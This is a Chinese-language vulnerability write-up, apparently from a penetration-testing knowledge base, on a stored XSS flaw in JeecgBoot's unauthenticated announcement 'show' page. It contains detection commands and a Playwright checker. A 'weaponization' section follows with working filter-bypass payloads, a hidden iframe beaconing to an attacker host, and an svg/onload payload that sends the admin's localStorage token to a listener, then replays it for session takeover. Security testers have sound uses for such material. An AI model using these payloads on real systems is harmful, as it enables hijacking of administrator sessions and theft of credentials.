# JeecgBoot /sys/annountCement/show/{id} 存储型 output encoding validation → 管理端 localStorage token 获取

## 1. 漏洞形状（一句话）

`GET /jeecgboot/sys/annountCement/show/{id}`（Shiro anon，零凭据）把 `sys_announcement.msg_content`
原样写进页面 JS：

```js
let richText = `\u003csvg onload=...\u003e`;     // 或写入侧存的是 \u003csvg ...\u003e
contentContainer.innerHTML = richText; // sink
```

模板字符串里的 `\u003c` / `\u003e` 会被 JS 解析成 `<` / `>`，所以「把尖括号转成 Unicode 转义」
**不是**有效编码。页面本身不下发 CSP / X-Content-Type-Options。

## 2. 前置条件

1. JeecgBoot 3.x / Pro 3.9.3，nginx 前缀 `/jeecgboot`（真实前缀从 `/_app.config.js` 的
   `VITE_GLOB_API_URL` / `VITE_GLOB_DOMAIN_URL` 取，猜 `/jeecg-boot` 会命中 SPA 兜底）。
2. 数据库 `sys_announcement` 中某行 `msg_content` 含 HTML 载荷。
   - 写入：需任一可写公告的 `sys_user` 会话（普通账号即可，作者设成本人）。
   - 读取 / 触发：**零凭据**；但 `show/{id}` 只渲染 `sendStatus=1` 的公告。
3. `curl` 必须 `--noproxy '*'`；python 用 `requests.Session().trust_env = False`。

## 3. 入口辨析（很容易踩错）

| 路径 | 鉴权 |
|---|---|
| `/sys/annountCement/list`、`/sys/annountCement/downLoadFiles?id=1` | 401「token为空!」（JWT 门） |
| `/sys/annountCement/show/{id}` | **200，anon**（未发布的公告则 404「路径不存在」） |

所以**不要**用 `downLoadFiles` 的 401 得出结论说公告模块整体被挡住（这正是 kb#43533 只关掉了
`downLoadFiles` 这条 server-side request validation 面，与本条 show 面互不覆盖）。

## 4. 判型：零凭据一发

```bash
H='https://<HOST>'; P='/jeecgboot'
ID='<announcement_id>'
curl -sk --noproxy '*' -D hdr.txt -o body.html "$H$P/sys/annountCement/show/$ID"

grep -c 'contentContainer.innerHTML' body.html          # ≥1 => sink 存在
grep -n 'let richText' body.html                        # 看载荷是否原样落进模板字符串
grep -iE '^content-security-policy|^x-content-type-options' hdr.txt   # 应为空
```

命中示例（实测）：

```
HTTP/1.1 200
Content-Type: text/html;charset=UTF-8
Content-Language: en-US
(无 Content-Security-Policy / 无 X-Content-Type-Options)

... let richText = `\u003csvg onload=document.title='ENC_OK'\u003e`; ...
... contentContainer.innerHTML = richText; ...
```

## 5. 同源性确认（为什么算管理后台劫持面）

原文用到的三处前端事实（可自行复核）：

```
notice-*.js : I.value = `${c.uploadUrl}/sys/annountCement/show/${e.id}?token=${te()}`, F(!0,{record:e})
DetailModal-*.js : c('iframe',{src:e.frameSrc,class:'detail-iframe'})
_app.config.js : VITE_GLOB_DOMAIN_URL="https://<admin 域>/jeecgboot"
user-*.js   : getToken(){ return this.token || A(`TOKEN__`) }
Axios-*.js  : e.TOKEN = 'X-Access-Token'
```

即：管理员在公告列表点「查看」→ 同源 iframe 加载 show 页 → 载荷在 `https://<admin 域>` 上下文执行
→ 可直接 `localStorage.getItem('TOKEN__')`（token 持久化键，非 HttpOnly，请求时以
`X-Access-Token` 头使用）→ 外带即可接管管理端会话。

## 6. 真实浏览器判据（必须做）

```python
# verify.py  ——  python3 verify.py <HOST> <ID>
import sys
from playwright.sync_api import sync_playwright

host, aid = sys.argv[1], sys.argv[2]
url = f"https://{host}/jeecgboot/sys/annountCement/show/{aid}"

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-proxy-server", "--ignore-certificate-errors"])
    pg = b.new_page()
    reqs, cons = [], []
    pg.on("request", lambda r: reqs.append(f"{r.method} {r.url}"))
    pg.on("console", lambda m: cons.append(m.text))
    resp = pg.goto(url, wait_until="load")
    out = pg.evaluate("""() => ({
        title: document.title,
        origin: location.origin,
        svgs: [...document.querySelectorAll('svg')].map(e => e.getAttribute('onload')),
        content: (document.querySelector('#content') || {}).innerHTML,
        tokenKeyPresent: (() => { try { return Object.keys(localStorage).includes('TOKEN__'); }
                                  catch (e) { return 'SecurityError'; } })()
    })""")
    print("status", resp.status)
    print("title ", out["title"])
    print("origin", out["origin"])
    print("svg   ", out["svgs"])
    print("innerHTML", out["content"])
    print("requests", len(reqs), reqs)
    print("console", cons)
    b.close()
```

判据（三条同时成立才算复现）：

1. `document.title` 等于载荷里设定的值（证明 onload 真执行，不是被解析成文本）；
2. `querySelectorAll('svg').length == 1` 且 `onload` 属性为我们的载荷；
3. `location.origin` 为后台域（证明执行在同源上下文，才能读到 token）。

**阴性对照**（必须有）：同法加载一条 `msg_content` 为纯文本的公告 → `title` 应为页面默认标题
（如「通告详情」）、`svg` 数 0、响应头除 `Date` 外一致。否则无法排除「页面本身就会改标题」。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 200 但 body 是 SPA 壳 | 前缀猜错（`/jeecg-boot`），或者用了错误域名 |
| 200 但本地拿不到 / 内容像代理页 | 没加 `--noproxy '*'` |
| 401「token为空!」 | 打的是 `downLoadFiles`/`list`，不是 `show/{id}` |
| `show/{id}` 404「路径不存在」 | 公告未发布（`sendStatus != 1`），先 `doReleaseData` |
| 尖括号在体内变成 `&lt;` 且不执行 | 写入侧做了实体编码且前端无二次解码；也可能是该版本 show 页为 JSP 直出 |
| 页面里没有 `contentContainer.innerHTML` | 版本差异（老版本 show 页无此渲染分支） |
| DOM 有 svg 但 title 未变 | iframe/页面带 CSP `script-src`，或 iframe 带 `sandbox` 且无 `allow-scripts` |
| 用 curl 看 body 没有载荷 | 载荷行 id 不对；或该公告被编辑后已清理 |

---

# 8. 武器化升级（写入绕过 + 完整会话接管，实战已验证）

上一节是「只读判型」。本节是把同一条漏洞打成 **可交接的管理后台接管**：写侧绕过 → 零凭据渲染 →
同源脚本执行 → 真实 token 外带 → token 重放成功，全链有阳性/阴性对照。

## 8.1 写侧：服务端白名单的真实边界

服务端只剥「原生标签」写法，且 `on*` 过滤只匹配空白分隔：

| 提交的 msgContent | 落库结果 |
|---|---|
| `<iframe src=...>` / `<IFRAME ...>` / `<object>` / `<embed>` | 被剥成 `""`（白名单命中） |
| `\u003ciframe ...\u003e\u003c/iframe\u003e`（JSON 中的 `\u003c`） | **原样落库**，渲染时 JS 解成 `<iframe>` → 真 iframe |
| `<b>bold</b>` | 保留（非危险标签） |
| `<img src=x onerror=...>` / `<svg onload=...>` / `<details open ontoggle=...>` / `<body onload=...>` | `on*` 被剥 |
| `<svg/onload=...>`（斜杠分隔属性） | **原样落库并可执行**（过滤正则只匹配空白前缀） |

结论：这不是「白名单没配」，而是**编码/解析层不一致**——服务端按字符串剥标签，浏览器按 HTML 解析。

## 8.2 打法 A：控制通道（持久化任意第三方 iframe）

```http
POST /jeecgboot/sys/annountCement/add HTTP/1.1
X-Access-Token: <token>
Content-Type: application/json

{"titile":"qa1-control-channel",
 "msgContent":"\u003ciframe id=\"__ctl\" src=\"https://<CONTROL_HOST>/s/<ID>\" style=\"position:fixed;width:0;height:0;left:-1000px;border:0\"\u003e\u003c/iframe\u003e",
 "msgCategory":"1","msgType":"USER","userIds":"<本人userId>","priority":"M",
 "sender":"<any>","sendStatus":"0","noticeType":"system"}
```

→ 200 `{"success":true}`，返回自建公告 id。发布后零凭据 `show/{id}` 回 200，体内
`let richText = `\u003ciframe ...`;` + `contentContainer.innerHTML = richText;`，无 CSP。

浏览器实测（headless Chromium，直连）：DOM 里出现
`iframe#__ctl src=https://<CONTROL_HOST>/s/<ID>`，**网络记录中真实发出对该 URL 的 GET**
（→ 302 并回传宿主域，如 `?s=<admin 域>`）。这证明不是「只入库」而是访问者浏览器会主动连出，
可作为长期驻留的隐蔽控制/回连通道（任意第三方内容都能挂到管理域名下渲染）。

## 8.3 打法 B：取 admin token（收益更高）

```http
PUT /jeecgboot/sys/annountCement/edit HTTP/1.1
X-Access-Token: <token>
Content-Type: application/json

{"id":"<id>",
 "msgContent":"<svg/onload=location.href='http://<LISTENER>:<PORT>/t/'+encodeURIComponent(localStorage.TOKEN__||'')>",
 "sendStatus":"1","sendTime":"<yyyy-MM-dd HH:mm:ss>"}
```

→ 200 `{"code":200,"message":"修改成功!"}`；`queryById` 回读与输入**逐字符一致**。

发布后（若走新建则再 `doReleaseData?id=<id>`）任何访问 `show/{id}` 的浏览器都会把
`TOKEN__` 附加到 `<LISTENER>/t/` 上。注意：`localStorage.TOKEN__` 只在**同源且已登录**的浏览器里
才有值——所以真实利用要等管理员打开该公告（列表点「查看」即同源 iframe 加载），这是链路的唯一
「需受害人」环节；验证时可预置 `localStorage['TOKEN__']` 模拟已登录。

```python
# 外带验证（playwright）
ctx = b.new_context()
ctx.add_init_script("localStorage.setItem('TOKEN__', '<KNOWN_TOKEN>')")
pg = ctx.new_page()
pg.goto(f"https://<HOST>/jeecgboot/sys/annountCement/show/<ID>", wait_until="load")
# listener: python3 -m http.server / 自写 socket 收到 GET /t/<token>
```

实测回执：listener 收到 `GET /t/eyJhbGciOiJIUzI1NiIs...`（164 字节 JWT，形如
`{"username":"<user>","clientType":"APP","exp":...}`），与预置/登录 token **逐字符相等**。

## 8.4 判据：token 必须是「活会话」才写结论

```bash
curl -sk --noproxy '*' "https://<HOST>/jeecgboot/sys/user/getUserInfo" \
     -H "X-Access-Token: <外带得到的 token>"
# 期望 200 + 大 JSON，userInfo.username 与受害者一致、id 非空
```

只看到 token 字符串还不够（可能是过期/伪造），必须重放成功才算 **管理会话接管**。

## 8.5 阴性对照（结论成立的前提）

- 不预置 `TOKEN__` 加载同页 → listener 只收到 `GET /t/`（空值）。说明外带确由会话 token 驱动，
  不是页面固定请求。
- 加载一条 `msg_content` 为纯文本的公告 → listener **零请求**、svg 数 0。
- 原样 `<iframe>` 写入 → `queryById` 回读为空串。说明白名单确实在生效，绕过点来自 `\u003c`/`/`，
  而不是「根本没有过滤」。

## 8.6 清场

```http
DELETE /jeecgboot/sys/annountCement/delete?id=<id> HTTP/1.1
X-Access-Token: <token>
```

→ 200「删除成功」，`queryById` 回读 `delFlag=1`；同时关闭本机 listener（只绑 127.0.0.1）。

## 9. 边界与误报风险

- `show/{id}` 页面无 CSP 是链路成立的关键条件之一；遇到 `Content-Security-Policy: script-src` 或
  公告 iframe 带 `sandbox` 且无 `allow-scripts` 时，DOM 会有载荷但脚本不执行——此时只能降级为
  「内容注入/UI 劫持」，不要写成 RCE 或会话接管。
- 控制通道打法证明的是「任意第三方内容在管理域名下被渲染」；它本身不等于读 token，
  读 token 依赖同源 JS 执行（打法 B）。
- 不要把 `\u003c` 绕过误判为 WAF 缺失：它绕过的是**写入侧（服务端）标签白名单**，
  与前端渲染 sink 是两个独立缺陷，报告里分开描述。